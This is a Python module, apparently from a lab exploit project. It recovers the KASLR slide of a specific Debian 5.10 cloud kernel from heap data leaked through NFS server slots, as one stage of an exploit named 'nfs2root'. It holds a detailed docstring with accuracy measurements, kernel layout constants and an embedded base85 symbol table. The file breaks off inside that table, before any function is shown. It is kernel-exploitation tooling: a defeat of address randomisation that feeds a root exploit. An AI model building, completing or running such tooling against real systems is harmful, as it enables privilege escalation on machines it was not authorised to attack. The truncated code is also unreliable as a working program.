#!/usr/bin/env python3
"""slide2 -- replacement KASLR-slide vote for the nfs2root blind heap leak.

WHY
---
``nfs2root_final.py:230 vote_slide()`` votes over an 18-entry hand-picked
anchor list (ANCHORS).  Measured on the nine real blobs of the lab it has
0 recall: 9/9 -> None, including the one blob that really contains kernel
pointers (a kmalloc-64 kobject slab page), where it harvested exactly one
vote for the correct slide (threshold is 2).  Its anchor list does not even
contain ``dynamic_kobj_ktype`` (KTEXT+0x17bdca0), which is the pointer that
appears 10 times in that blob.

WHAT THIS DOES INSTEAD
----------------------
No anchors at all.  The blob is scanned as 8-byte words at the alignment
residue where the leaked objects actually sit (``struct nfsd4_slot``'s
``sl_data[]`` is at slot+0x47, so word starts are at blob offsets == 1 mod 8),
and *every* 2-MiB-aligned candidate slide is scored by how many of those
words land EXACTLY on a symbol start of the shipped ``System.map`` for this
image (all 86 499 symbols at or above KTEXT, embedded below).  A random
kernel-shaped pointer almost never lands on a symbol start; a real kernel
text/data pointer lands on one for exactly one slide.

    accept  iff  best >= 4  and  best >= 4 * second

Optional confirmation: at least two well-formed 64-byte ``struct kobject``
chunks (BTF-verified layout: name@+0x00, ktype@+0x28, kref@+0x38) whose
``name`` resolves into .rodata and whose ``ktype`` resolves to a real
``*ktype`` data symbol.

CONTRACT (see also --help)
--------------------------
    vote_slide2(blob)                 -> slide | None        # blob = one 4096B window
    vote_slide2_ex(blob, ...)         -> (slide, info)       # info = full scoreboard
    vote_union([blob, blob, ...])     -> slide | None        # several windows
    scoreboard(blob, residue)         -> Counter{slide: hits}

    window  : words q with KTEXT-SLIDE_MAX <= q < KTEXT+SLIDE_MAX+IMAGE_HI
              (= 0xffffffff80000000 .. 0xffffffffc3800000; the brief's
              0xffffffffc0000000 upper bound is WIN_HI_BRIEF and loses the
              top ~6% of the slide range)
    residue : argmax over r in 0..7 of #{in-window words at offset == r mod 8}
    slide   : multiples of 2 MiB in [0, 0x40000000)
    thresholds: min_hits = 4, ratio = 4 (best >= 4 * second)

DATA
----
The symbol table is embedded (zlib + LEB128 delta of sorted uint32 offsets
relative to KTEXT, base85).  ``--build-symtab System.map`` regenerates the
side file ``experiments/slide2_symtab.bin`` and prints the base85 payload so
the constant below can be refreshed for another kernel.

CLI
---
    python3 slide2.py BLOB [BLOB...]            # vote, one line per blob
    python3 slide2.py --debug BLOB              # + scoreboard (top 5)
    python3 slide2.py --union B1 B2 ...         # vote over the union
    python3 slide2.py --selftest                # tests (a)..(e) of the brief
    python3 slide2.py --symtab-info             # size / sha256 of the table
    python3 slide2.py --build-symtab [MAP]      # regenerate the data file

MEASURED (python3 slide2.py --selftest)
---------------------------------------
/tmp/blob_cred2.bin, ground truth slide 0x1dc00000 (proven two ways: name
pointers -> rodata "holders"/"notes"/"bdi", and 20/38 vs <=1 elsewhere):

    pass 1 window  38 in-window words -> best 0x1dc00000 hits 20, second 1
                                        (margin 20x), hits at +-2 MiB = 0/1
    shape check    11 well-formed kobject chunks: bdi x1 (class_dir_ktype),
                   holders x6, notes x3 (dynamic_kobj_ktype), confirmed=True
    other 8 blobs  all -> None (7 have no kernel-text word at all, /tmp/gi.bin
                   has exactly one hit = below threshold)
    FP floor       2000 trials x 400 uniform kernel-shaped words: 0 accepts,
                   max 3 hits (threshold 4); 2000 x 512: 0 accepts, max 3
    translation    every word +2 MiB -> answer moves to 0x1de00000 exactly
    robustness     keep 75%% of the 38 pointer words: 200/200 accept,
                   keep 50%%: 200/200, keep 25%%: 151/200; the smallest number
                   of genuine hits that can ever be accepted is 4
    all 512 slides a synthetic 4-kobject page is recovered for 512/512 slides
                   (research: with the brief's 0xffffffffc0000000 top bound only
                   493/512 are reachable -- see WIN_HI above)

Threshold-4 is only 1 hit above the worst accidental peak measured on random
kernel-shaped words (3).  If the deployment can afford it, pass
confirm="require" (>=2 well-formed kobject chunks) as well: the only false
accept seen in ~20 000 adversarial random trials (1 in 2000 for blobs made of
64 page-aligned values) was rejected by that gate.
"""

import base64
import bisect
import collections
import hashlib
import os
import random
import struct
import sys
import zlib

# --------------------------------------------------------------------------
# image geometry (kernel 5.10.0-46-cloud-amd64, Debian 5.10.262-1)
# --------------------------------------------------------------------------
KTEXT = 0xffffffff81000000          # _text, KASLR base
KSTEP = 0x200000                    # KASLR slide granularity (CONFIG_PHYSICAL_ALIGN)
SLIDE_MAX = 0x40000000              # KASLR range (1 GiB, CONFIG_RANDOMIZE_BASE)
IMAGE_HI = 0x2800000                # last symbol offset in System.map (.brk)
WIN_LO = 0xffffffff80000000         # vote window, low  (_text can never be lower)
# IMPORTANT: the brief said "words in [0xffffffff80000000, 0xffffffffc0000000)".
# That upper bound silently loses the top ~6% of the KASLR range: with slide S
# the image occupies [KTEXT+S, KTEXT+S+IMAGE_HI), so for S > 0x3d800000 the
# image runs past 0xffffffffc0000000 and *no* pointer can vote any more
# (measured: a synthetic page at S=0x3fe00000 scores 0 with the brief's bound).
# The default window is therefore derived from the geometry and covers all
# 512 slides; WIN_HI_BRIEF is kept for reference/comparison.
WIN_HI = KTEXT + SLIDE_MAX + IMAGE_HI     # 0xffffffffc3800000
WIN_HI_BRIEF = 0xffffffffc0000000
RODATA_LO = 0x0e00000               # .rodata   (vaddr 0xffffffff81e00000)
RODATA_HI = 0x1156812               # .rodata end (size 0x356812)

MIN_HITS = 4                        # >= 4 words on symbol starts ...
MIN_RATIO = 4                       # ... and best >= 4 * second

KOBJ_STRIDE = 0x40                  # BTF: struct kobject = 64 bytes
KOBJ_NAME = 0x00                    #   const char *name
KOBJ_KTYPE = 0x28                   #   struct kobj_type *ktype
KOBJ_KREF = 0x38                    #   struct kref kref (4 bytes)

__all__ = [
    "vote_slide2", "vote_slide2_ex", "vote_union", "scoreboard",
    "detect_residue", "residue_counts", "kobject_chunks", "symtab",
    "symset", "build_symtab", "KTEXT", "KSTEP", "MIN_HITS", "MIN_RATIO",
]

# --------------------------------------------------------------------------
# embedded symbol table: zlib(LEB128 deltas of sorted uint32 offsets from KTEXT)
# --------------------------------------------------------------------------
SYMTAB_NSYM = 86499
SYMTAB_ZLEN = 50910
SYMTAB_SHA256 = "4203644c45e041334205b177ffc8ee8afd702914e12e53f7f62f7d982fce34cc"
SYMTAB_MAP_SHA256 = "0"

SYMTAB_B85 = """\
c-qvxO_JqUlBLIopZ8~G?(m3=$jZvfOk`GdQM$TFf?aG<ND&IrB0XadFd(HlqTC@xIJqL^0wBEtECEZvgd<L{1S|ndz!G@Aqj>Hf
^+U2bqgjOinb~{5#l5OWRgWJ1k5c`AUdAH5|L<d+r%Tf{&2;ISz90Ji!sjpyP19_bMW1W2mtEhkkLI|iu5Fw7(oL7Sn5%ZY%=!j>
an~REX4tR&&^4XDJhZL8suvlHW*EAu*y}X(smrM!#>;fsimB-Hq95CfW-8ZexwLwvb}7<SZN*&lQ{C+4bQ!OkuHY#8ZY=dSOEFdB
CFy0mcDsyq+v%gvsq0ft!(42a;ow>(U02_|K6GPgDs&aP=ai1idg)WY7Hy+z9dx;6>f2dwGpuF1yr=1+t8cX;%O$OsrWu;H&1>2B
`Z>PRCN4p*J70L8?)#6n(cSlb+l`lzmFbqN?lg^M(z12yWysA^XbI9<9#<A5_eU|6+hwo!T8mmP)qETDRlR@PXn~5R(S48QR%>DO
n*A^pdjB>}^?b?tx!Y16m*cu#w#Rte-g-U4>5<c{b?UX$<)|C$doIaKp~cusJ)ZHV2dF1pHTr=;PpliY@Ve@1D)e|S+lAj3U6(E<
ua`V<!&UC)dU@y)+Sd*1rME&?x)kd#mm>9}-aND3dZm6?wB?R+tkZbcLoAxTUiB2)p^4Y&wrbb&(?iki4STT^Y@k;6rSH-c=u+G3
vmIvctJS{MuhWIkoCjUc(DNdEQD5tZHl@kWr}2k2E+2k6Q=u)TE9w`$%U)zX0WIcOZ)G#I`r>8#VK24h#qt=Mte@-~9(JRbXm#Ow
GTeURWp?i=-e}fC<n>l9+|d2${Ls;2|BP%Y@A0f}-s)X{)c2+|7d)R;r)klW>p^OBjye?WUhvO*xoAgB<z9`I*16t_O^0Ew=4!2u
n%~Fkc-09@N7<eqoT@xlqqc=E;BOjTY|Dl$wW8(9U9{}ef8v8zz!2!uA38AlwLgCe^RW9u<4>a&;Q0El@h>}1V9+ktv(nFJzeMuO
vGC1Q{1b1U#$vY7iC<rz>-iaf+rEBkH*3q3jgAvXF^@&tHS4AI-_!VLc@{nPNc%Hu)3Xco_rVV=$!ck1jz!#P+(Ltq*e?DTU()Lu
=1<ykh0f((?u9l3ORDcVxCrfGnIv7b|9R)0bz1uMo{w_S+pgvIN$;j_9%R6Di@K1Z|9c-^=rs6OS&>*-o#i4{__%Og=R=8$Ya2gB
S(W)*q}Rg8P_3VH%g+ow=B(pX=;GTflfmJhFFcTz?KWu1WKS2YM2FqeI#l}lagzn<bWU2|SnLj6rA}Gzzie9OLMB~LO?ThTb^>WB
yN*4b^#$#v(*U!n_?-==3mQ0vd%5a+wK)3TjKkpg%MO<^0E_>m&q?;E)h)^!=&atCy2rb8{jO!i#_GXe$M>yVF_axPch;(D2kezB
k2f?saVg}tWc=p(D5t8GL-DaJ^~zb#wdaWHZ+dw0S)AsJ{FZ*MUn-rhEOT_(%hVnZ&c}cS=wt1^dxEkRu_fjLd&xu4TFQL&7@^!W
JNKhgJ<74M5!TD`w#sK}v+91e^^Qw!hpaW9KkYi_@;^y-mm6BOHVKEk>E~sbE^Cc#UM@r59Jiy?#yD`)o!(Brl#{+?Dl;oDv!ZRD
wxZ=k9yT*NDsqssH_lYz4Gw%V&v|+F#~rhzy?50rWt|vp=O$}u<gPC~mhC=2a~C^_r^uSIY7N$>*&4ZI*@6Q9gHOnEtw;5;Pi=Sp
&fAB<z!A%lu2{)tzYoJwH_h=#S=aa2uJ&4+9+ZA>n}fI1MRfD^c+>g)Q7a}hEPpCz*7kb3y5+6xw5EBx>8R(WWQ~X3$mNhL)?!X?
UBd+!RvabI2<xmPqqlCiYs$K%r*^IGoi&}l;)&GB0}P{gpH`0_<IM2aO-p$cd9JbDldkcobrhapA)R>O%j`8<Seiv|J74p0TZ`pQ
-zr1Czp=i0KbdObqaE|4M^>e!*1y#9r+48HZC;)KuvZHvL536i*Da;C?R4d#VvGeP^fF6*a9h(;&l7{(hHY*8ZdmPX@V)8lvuT7$
YzK6fboP6`J7cU`KO5Z~#yfcz=o_>-hOD(qP5eAtq~g%8zEwZ#E_-J*7$L3G4Fn~l@g`>`qhw1`g8+nVHhtq!XhntP4qZHUP!L0x
f9-OslhAwNd1M&xt4#TTFWahKPdwxQb>Vuo{=A&;99tJ=OMZ;k&&HwH(=KgZhs@gJmA8T&q32X^D8{>Nmln6pER<14yznrvMSv3k
K3T8BhDVQ8zDGCO27b={u*n&FLHiU=Ocq|2vjuLC*R>S#yBzni)b;6wl91A3a9uR=^@ivEUz=O&-U3O1w0+0FaxeUy-M(;;xU}4y
-`=Di%dczJQ^l~AO<uJ@*fjs{(|>Vmn*Zs4{dfQJf6zbZYPH$(@zncPX|8oG-TdqS?f<y^m;e6aw__26Dk|1^`NC1vzk!lvpmet~
tru)!(rRj#V1cv;Hd&C>M`O^r^|J%)X5g_fARF-DX>Qe4x4JkltB_-t^kZqi%98b)x0-B#9HZ`q2WXeJ8Bhyh7xRr}$GtUuZaAqK
Z&c}w=#2oo9Gb+tYm3NGcFEhOZTv9hbNlY=HhKBEuZu1O=+(}+A#bpbziOZU=|2r0%uD$sHHj@Hgdjxyz?N#C5qZcLb}e=`d{)cW
TiyV!{ahw3Iu=c^G@N~l&zt_VRdXqK&>S_lI}rWo?sX}dHwh#xmssKtv`kuD?dh8g+)a+Fz&9<W3~65Lxol<k$13m7e!a%Yz&F{v
j6`>w_fEb>n<WvcwCO11&W6q|bl@!;VNPw})Dh1SVadx0I_XU?6hr3);F;))>#dV7O5H3BDvSaA?QD6xVe}r_G}>(P3t0h5In27y
QeLW3wDdmyb}iY-G9?1zEskC1KKH^Xx;$YZu7F5JjwJ)+R-3cT_v^j{emm_$_A_vEsev9qy<zf|>c;iN6?-n6Iu5X&YP;4#3;q7i
!v$haT#?qY(of2;@V?=_wbzP9Xj`C5S5BBBzn_4+!c*Sr1*Sw_!|MkW-70*!&T;`bTZG&bTR?EbA=A+36L=GLmeW;!y<Bh8ZN6@I
Jr)~{ktnfL3@h)Zpg{jrP5(ys^GWCR!6Q;wIS^I@Gg^>3q3u!4wPFKb`!Ik@7M?3x5mTZ#Lk~&UFs%O?*OtM2+(2@q?+8%lnq#Vk
X+VD3hC_!d)v_kX(_s!rZ{6)o9VA6eIBh&g4~+D$-2K4C@Q3L>+fWqpmVOR%;RQIj$dXG~csMQQd5E|GoC?qal@E@l30xKT{-nKG
^8SOO)1TPQ-V0jaf><H~dVnAh7m%l$h!cKB970v4QNFH$Gr*(Vj4qRQEGMGDd~<5F7qY#KygfgNThM6$A#x`A>4c@mO4Wuf=w%qo
)!$$r$fnU2>UpW`Ap1U7y-q{F+<M%v-bTiO*U)9%I{7w5ZeY6dFuEp8!192ov5(pgiOBOHz}7N>7%?@I0!HIe?Vb-@8|V+L?0eb@
y^j8^;16;=`ldpAO`aRraEa`O?ll2E0Zy_YI<>+jI;Y!B=T_@P*sXZ4%QIU|b~EmMJ|mGhpFC;%v$+(K!AZ&^3N%ETgoWpT0Zz0v
b#`;0D-5LLzb`sV+ADdgj>~aI$>B*OuE=~JhqQ{I3A4`Hrr4FE@6pKuUN&VC2EDICYv*iKjoa7$1-X?n*#Z{|()XKjs!j`W0S*Rx
IMu*h9q1}BtUyb{|Jnx}BHyz2a_`$HP870Ki!Xmw?2f75aDfrJ)p5bPf%^$C<fYyPIcykqAOF!CR42bs>@(ny+a9;maKpO~Rf@x>
7m#_Ci_=?YgWP_<gbg7ASY8n}8|D%ihOcQ?+}Q$p(()>EMYQW2k{pVjgpT}n-EY`G!Wy8E9C7JTslj!Vl{q3exZbs6fxbpl*d{$z
r>|x`cn2L?J#vfdy(fjFn~5i=(@}D9^G)C->mNE@Z^zM3DbAITnOD8Xjp#{s&JTV4XuJdssT^&Au8V+kB-K-r=(MSl)4j4_vTE{j
+Tk*T&PNIbc6MXhR9febGax@qHcCfzGwuX$cDZpJ&>i(&w(IZNCHil?rTIEGf-Yx>)224HzxY@`+FppHU7vdH+U<JVw7-#K6ev{y
ow!@vdGZBuo_V<6@@ly==F<9fiJ*33LkULYqj265!zV+nmC?Tmu*o-Wh0Px}NJd{sCXzO-K_j7B7e_-IN1H_NA^WG-mF;laYQ71F
^qu#!fC2lbf2E1^t8*Ez#6%CAdPT(kVv8%t``45aC`ae3SRCfWpCa9qUN4ezPvUPWzXR~(DSWO3Yjkxa6q{lGno1IgP<*Io7JHrh
>GS+GlN9D?_x}?B-}x1?X?vy3rv2e3t&0(I(UZ<;{~^o8pB6(4g@xB!61Wr5PGwJ&2WpwBh9k3<$D<|2EXW1U1@J;fwE_9bdGm7w
X8>H50Yq|l&S}62vsu`z2Z0akjHw_ASf63KeqN8~%*p8$2xEk5i9GZ;)+>qR3&^J>3M>iQ$iYliYW#G8Bl@@0ggwEv_1p~GEgScC
4jOvWto>TEXHt&U!llL;W8;t*X-GnlL><Uy%;j2V^7Y_;J?GE*i(-KF{iwG$d3v4wOuVb3`>w#WB>QQnpZ03JZGSoau>CMU_iDS(
*Qpj#>$gwa`%%W-XpeRWYyI<FVk+9{ZL;~|`Cx*p_49H){(QQ1>#dn?Q=K}VWma4{^B_pdRy+`%2G25)J}+?JJGcR)#}m2A$X@4a
uOq##d%en*mpvw~!_NW)v^N@-Z!Vnj3cEmBuaLdaOH~TPtNo$vav$sE2LYT4D{@^)T?xWeyMXwoRw04nSw%0}i|<6EX>gdVvkT;~
`&x}eR|2puQo96KJ;=^mTTdf}MJL^+XWNfu!#DNpm#qj7$=>48_8p;z4or4!L-%vr|HxC7{d-?Q1S9)r{?s>TIAnLOLt4q(-}b9M
3oKVBK(3&6SHQZJ@=@UXloflFdA=`?PEP76!2cK86$*g1zvwv$6U#MV-MADsvMwX#<jkBS>+PCdcPQn31n8SyXlg9-S`l|)EM!O$
{#9QuF{(%9Vo}ANIOX7^Bw>y7CW)wfa$2Azs>u#p$gs*V$&%NA2;9x~P{<$)N}5d}$9VaxpMReDO1*{eX`LPW;Qa<Nbsgo0?u930
Sg8{&CuX9q#UtTK@Jthktp&CZegA!dM9vKaI7jXQcsUv^k(V_dB^O{IyM1&VgKYDU<<N6(`|U<HohMl&tOXBCk^5d!keJ^E?e!it
U?h_YYIVFm9mHshGkt3j<%&hSo--oD0}dIlI(@rQnylk}cf>`FrsWwCYha2yk|RUYIs>SXg80mMQ5#Pury&#&QpDOSKCk7XF3S^J
(dlIE^;)lYuy!-wwJ3shm7qGciEc6Oli$GAYLU5HqGzHIkcSq%R-mH@F|GIG#um+-YNCWj%eiA}aD3Umu&2C9zMvU;FzDh^06w*K
`O*nwnM)EqGAB4gJvGb$L8wf%Y!C?x;i%H#JqfO2`@m#yIUsb|hJjV);`HFjBp%mca+Y0NqRQJ@C5#MP#IA<^dJcMwTn4aJQM^!B
gwep)#pc9Y!YiVk3liTAe+EN#s-UZFd&?IT9gtb)^<69MjG4Fry{L|Z<0$qdi4bm5n@`4ei8PG%hG6k@1G$YAcQ*7ckOFE6j0T>H
AE>On)@-_x_|%poU=YByF`78vodN>=6~E*VfO9BJ<VQ{_aDPAUMhW(1F3OHZ1F{MYAT7c#OcF?0>y!r<7@O9~ing&A8%PcK0J3d{
ZmF8dPGP*Q)hsKLqCjYKCeT2^L$}`9)iy2ZcHQ*+aEvEoMXryW5w5$~9=68d`fg~kSxLKL&~78BQ&?IxEZfE&n|xYy7;44#va^7D
*IxZURzg;PdXrmT{%pUJrI{)jr9O(E&31S2x)XU-Br6<l4>HVb7CT-xvA`~fmtd2mKGiQL&Ry-+@g+UcXtz;tm*MCP2oe>HL=1yZ
F%nSNP%m|A_gXHfr10bN9$7w6f&RxI8NSJz>2`rm`f1i}tjWL2O4r)GIDEppQUDYn6H#YQtq*<zR4B%igJ`ulB`L6(8V(Cpfq`YZ
N&u0Z&%pjM2$Q>|EVDejmPOTi_XP5+!Cu&0llYV81eGM}B`$<#f=%+zJsVZ)WP3#f!NNr_O(@hw(snekUX2HLL+qw;-W^w;jcJGT
7dF(Z&>6USDkA6tj7^s~Pw53jUELf>b}na)K%0RQSI)0!_ghKRu(T449q$HT97~-N{N_OhX^8MrZmnx0fw@+gWH!N-z1sUWbzpP|
WnNze+97RatDB~<s4d<>j<9LiA}>!Z82fbywUQ3d+4M5V?!E0K{IwZZ#kn~5V!jS6R#p^sW#K<^%Q@60+agCW-YGroRC#1UuY(_m
+?X>yiJDNH!{ss7S@)*<zUibpT+j*I9nfb7ZJAo19EdA!dY*t`!OW!CUr_<o%ZfN3lR~n*83Nc8+!xQEjO=(Wu)>$q0LThGBW=*V
C<E~{UeDCANcnmyIdWdF&(>DfVBEF{e<1u#S_tfocaPZ0xtA*zaJw(n>UVLpWW$^D5RW`~2|Ndvm+fn+NDlhRI=ltG>3pSzBLNES
aNAk8gxyM5+tguRSTX#_7}?B&>cY@9@dhpTPKgx*Ah)8BMrP7=9a%LQ8`s?0!AZKrnM~mlcbly#!VYjmr^A5VWOe;)sKaUtRf-te
(YV+@A*T`5FTDmyEgpd$-*&^3Z-Ty9%$>-WytRH_w^d^XWCWY_F?fx7FZ{1%d5HD+t)c35*!$?P)(vJ5`v@n8%7$0j$JR)tBRu8W
<5%txI87RX@N}RoPe{|{vzAWWECUEAzhJ&zAdTps<aLq(E(nJjwh8Gdf;P7OKtSV)&LVugdyhocNl)&RQ%8!P6=z)a1gcCLb@{gn
C45m0kDprhdI<=aGyI$;w)5icf_KHRL5>+~nKrg96~W=S$8MHi;he}}=;Z4eJK_Po4!8iI2qp#4Ha~TW^n5BTxf5^1V!(O~_7E0J
yZyno{Un253Yz8BSZpy6aZ2~a4blG?Ao7v6fBcQbGdl-gfI;m>#{mPD-BC6O&3g-yjWbN<(ctVUD$Mo?yrhl~LFH~Q;~i<7O7JKA
SqFwS6^#=JrEIUakF7c%c`(g5fgKKAtFKtqCFzWPsrEbRrmT&4BLz1FTk0toT$1)T`@>m-+gQm=mh+7OcYSOwu$nv}|2C{T8+%1&
PM2^z$(QIZ@V0n|*+qIE8(HfG+|>JcRn2g63D`4~!1sFROi<`QN&#`Uz)@uVqb^{)Yr6?Zr_FaoR!0j2iJ(bTjOAXnS)1ftF7tiS
i5X-txnrU>-Px7Is!q%7XDquc*WUF5Rd%x}Sjj0eBh@H`u2Wo(pLf#A#r)VG+d}}O!ZNQv9e)f|;*~!N8N$?YJO<q#xozz|(t6M@
wAh&ZCRkk9a57_`_4eIda}zQcGFVhEF3=33aK4oon5N?xk<V@*5fahpwF}pjy?HvE3^jgMr5?`&xK7(GO=kCOPGGQLCLL0!8o)VP
;eM}pi2ux?+6V_x07Y+>j_}b<uLUo)OYRZqQAw@$YK+jx4n;O${@wDId-!-=`&}S~Z1P&eAXxCy8HBE9E?|hqxES>mBrk`^LAyYb
rpI!n-o4&NCxEDY3BpBo6ErSgT`yOisJ9i)lOh_0iMr)}xi9Y!oqB(7=crOYLFND-K<-HkHoAy*>1QXD!an&x<Niyk0=fh3lQJrG
1Q-BaVZmXow6i;$;?RvB*#P~TVHn_^GS$R8uxo-+D4*N{<^X6zdy@NrU6f||x5W9~O_`g`hmmWX-*Y!!wT(ZPUr}0dDUaGj=Y(!&
c8P<w(ojxet{h8|wz|=Vr;MRhy;52u!_txo)b@`hUTo^16CC&LHdUk7r3<7WtGSiqTiDV0)~?QHn|(QSbLDcn>wf%5f?q>G1aQGf
8AG&W(Yz%LC|KLxEHo&DQRLQXNZA=7*Fp~HlnY@=hC9o(-v<KJhOn=4h*`=SU#Ba<l4(#n$=j7<K^j14$aGP1)dau9pAYRQ8IJ0>
b{yI9zD8_v+^7#v4=nuVQU)nmwqIi#*OJU=NK_=^BSB+fZ2putpw{K2joO^*u_+`NAKQJGKi_mUYvsq8$)f3C9#@?k+28RI5uH}t
y9uJ>Qy~tkA8gDPcM^#v1q!`6$Xd8|H!XwmBs&oYzqs0l;n$<F-Kw?j$w@LwyL?YW+N9&BAd7Go!9N&RUIWr)i?zo}3=XY(j;S!h
S~##K4PNx7o~#w*4?vZj6&bK<icp@Q%lXYhxU+B854M)KV?jc$Hzi8nRRyysWtc8~a{aq8Fc~m0wNDb^QKnp2bQJ8(tSaT-IsLA#
9PF$h7U^QH;EK7D=d4@}uGhEeG2aw@Yeik8)1IT?zBy-rm2Q3gGO}xpfpYzE*SiUbvc*WHVRJihliYW2TxaBF3U$C}>hJ?)FKsR&
p|#R($g&O&aY5(BT(gtsli%SVKb(ZeGB>6aasCF*dwcSCuykAD)Fzn9|B)w4*t*{2U)$>Ww7jF80AX0}*etDs(Mz}0HW!X4lN^tH
AraG7U<HMh<iTLOk<JTRv)+TmsP=X}-Iu2>+^$KEd5~=Z;vSXnjr2niupi1VWr1#~!Lvoz9GCenr$0U-lt^c(FW_1Vj*vFwOpyRu
Pa~5gLqfi8XyEE7_=e2g8=?b9;BoS{K$?#5!d9=RuHW~7hA0J*?scX~K1_$t5d($D(XP(q_x&-*SWFe~mLkM){N~8F$xTmzc&yCg
y-v1T3LGo5voL<m>S7lq+Us6w-6}A#5n#<jmenOQGi;akKj4Fq1E4NXlv_gl&ehrd2M|W5c!rp7e|B=5<O^8-1UEg3_gy01X?Z-o
nILIcuVfwiDFD+DrGBjzWi+e`r0pJy1qg$bt&hAsT)Is_8UpK9h+k%D5x^eH=@zAyql``5yvj$fM8V-lOq2~f<Uw$~yOJy5SO{2=
rI0nw&eKtS$_7uoP&Wixg}rf^KlJpkV?9s`kf8wcuD|AS@6dGmGy4+hhv9{{@f1P4K7wxItPP38`O<vHUm`!JfN3jUpD%haMFH14
sPa<zDV>62xge*=U6l@?o7sF*t*Z<%Or2lwl-pf?T0ZPEDKuH5>F4Ak=3%a4;VtN_kPaHDI8F~y>LAx-mk%>%xti`@E?;zBr}st6
0TWerAE3}vYb=|Nh(8-44#b+edY22QuR(hb8)aw~#qy~B0yfr@3cWi?7cg>i9EXqSN9a|!6!~QrM%?QnJZ}OGut?VBc<<+bK3@Ls
KlAq=gqJNPZITwrEC(?6R8rVEb9p5GT0)4fo#efB8@|#qpqsvYlnrE6Z6xi{rQH5}y~D$1Q&XN!GA7y_5kygk5h}e74tJ(6eHN%_
WHNN7@VbwqQdBwqcL{H#?K!&RK!(y4g;iEeSb1~ozLYr1waRRj<HJ1|1>yN<LI`eWt6i+f0b3oI@p?BR9)V@O#I6@}<A);D=k(+L
JR0g|>krFcPapGrhjF3L@qH#L8~;{+{BP#}dHkG?{{;()BcK*loGmn<Pdxe1&WeZR-^y=1;?zO=YUGMar}X>mZ2A>9+Zqm2W1*A}
49%wJwA8NlTbP6vD>$&^?pl&>X>tU>)T`m|bZ#FIET&q8^9F==#8HEZ<{56Cj?MT`SdEXZNx&L8C{hqMn?AoT_my!njY&4g#RFVG
W42Z2WIk)xwCA>_#$mtZIJ0$&K@YZdSc)sk^Ci66;fiq^e*k>1CfNtVr$V$n<u<hLt{ehbx6%c$@=%mvdVgz*Opq*`rLwj10n)8f
_cM#7AWv(~HvjW)+NL=;G6H6qnh<2rJf2yke)-U;?pd);(G)>}{Ic*PR2I6h*z@k<c%8zUV<3p;)S56^M^ZsPPDs||?)H^kAbGvH
a02M*lNs`9s(KU4tF=-*Tf)5?YZ!aFo_hP$O1gi@LAepyD2@n!SSqYjwa{DxgIqChr0$=BwYRJ*JU*|1T4c?qnnQ>^(z{eR1?>_p
V6A!*Q#ua``h7tGYq`onEYJOl1KbPu4o&V=!XFjWH9L<FzSQ#%#vSJRRaV;`I(g-}g?jDBsf_yRDr=d{0a{8~V_1}h!kA3;V6T?P
49yOz(&9K{Hd|jN%F%I`B5{`T=G1aIBz%;RkzQYSbsdg!e<RVN#V<jaPJhZ^%(v-AphD{J0A!PJCeWiKJ*<xzikA=>B%##&|LUXt
|Nf)dbp`DPHYP0xS)oTWoncPXx&-fF1?OloAjKu9*3l`^lPm~^Jpfz#Kyex=4T=hOT@kIPup?=4hBhrl@XkrjX!{>j^xR)U`{eu}
kn(}rZSJbIhO{mdP`TCT5u}{O{8ZN=i?xDGxD%@4(95G*NDS1RqrE=J^~CP!;a#r3o$KYc=xfK#Jrrg{W0J4C!G_F-12Z{<M^sbD
;_tWPDwFh~I4loqx!vURNzrY$yxol*rjO;il=JV$UuUy475lZ*4>C{h0no-Phps*DX1D^Q074|T#$Z0k`C(V*D<xtaD-P2o(c=}l
9@l=+(}G1{lFz`&!%UIKh_dopHDg5qupzG|9OEF;!Bz0lXw+NpieTTHt#0O<`v9&cBSZmR5er?Hq&j7&+VN)sD2jhjb8@4z6RbMd
sGPCWt5?n>Rf1p?{C(CZY+u{clCss#S<Cd2pLfVAG<tT40pXTA)<6f8$~G-$<YiArRy&({bp*<8c<UsD*2pR7r`^8bq6KaQpTd4p
?7p1LUHSNGx$#nZzE^qQ`8v6pPpKhziuZ<<JFrK$>8DLNq-n<=WG>~#uXNPf>o#nqoqZ1F7j{N(!tnC7kj1VXpv1Z);PMU(FtbQ#
)R?OI^7@>7OS|)<@HqFY)6ZDNS|R2BNK5S!1`M0o!P4qpgw|O(L5w1E*vwlW&1Eu|=LTXDa=os<S#N7_=9AOdT7Cse$^CT->D?R1
$vdv>4315;=?M0#c?Hy24mXN&<U1&CRCu;42R6lK(d&@<ydFZt+fC-SgkDrqY$CMmwOQo^<zOq2<rAm-nOvQX!*p|*I${QVg@2*V
<hVq|(*1{o1SSJV@&od0_)~Wze6xd2p)am)7i;t@eHRWz>5St|NpgB_x0#^kw_0}+)g*IF_J^fNS@5QBc+MZwr|mIS)BD68y3SC?
N_s+OGxOVMDP}j&mXLu9daJ7rAWv2ClG*I=Cdqk~!d*Usf-=MQpyQ+p;&tC1IzMd5<ztl5nLlq|Oh3IRg5C9Ve^l#Zxw<>6h(dIb
ty<oZ3NNu?>LM<fqac)>iHiR6*}U*B(Zoygvr}xJ$x`JAs!0BGy!A3`?HH)-8bzAD8<?jcc3!7*O|yAq^Zkexu|i=N6)&=K#CKY;
3uK_KizL<y-2xzFr3j*EEG!nxSQYdRxAS##WrMXlqf;JFs1zwq)9S3sYir=Rsf#&w#xjz5<N^oW43_$~oE53*0}9X5xZlqJz?IJE
6IM9sP|Xa+2-mpXfg~j%%domj;dHawz;N3(!e^aM?&8!PIO&=}*aS$>^glX~I|_Qa<Rbm1CY|cKv!lE-J~SWC+g?}HM@wg#F5iM=
u(z9F23e$H{#uQXMrIwoAI6_~)-sE`^E%^i-SHX41v<8|VB8xo0|wS6s=GkXdkq_!CZ@55eY;W{hy<}vcS$;1XC~`3-qKz;t}AHS
NM_4dvODj`m-W+F%dytoROOxmRi_8_+s?uRBzS5eX`O~N#Cw9(F8gQdr|;aq8I9%o=ZEVzoqxM42#|&Pa=bg4TONNkf0D0wIJq?c
SN7F9s|_{FmT<YHP5*B2s8fA4TCMiSQV#SMbZ(BDOC0Idk4=_u#+Si2qa+tueu}s~sS4<&ku8TpN^d5XF?YO`pu|y=Px*O+S5!fd
r15W|HIlMxdpsrun$2E0PHe_c<GX@eZ6DnTE~9en4H94jw_Ksq9%VBO<8O}os4@MN`pr|T#$OAyeAYh^RIcUnBLM!(Tt*HQV+l)<
{$`TFSa~_BJk<(_YY2FQ@1+~7)-;O8^6TXig&LjWXp3?;i+1Y<29$qrhf7T(ADJNS`tbt}X9Y3t__7!CA9c#KzxE#**G_t?WYnEW
LA1gw)pD|!zx%u@)YzW$V=l}Pq|vZ_<waPT1be^fU93SELno>xC)y7RtOTCMYq!@C5KQKdUTj;nzlCdRJi0EpgwfEM;e|(3Y?9$T
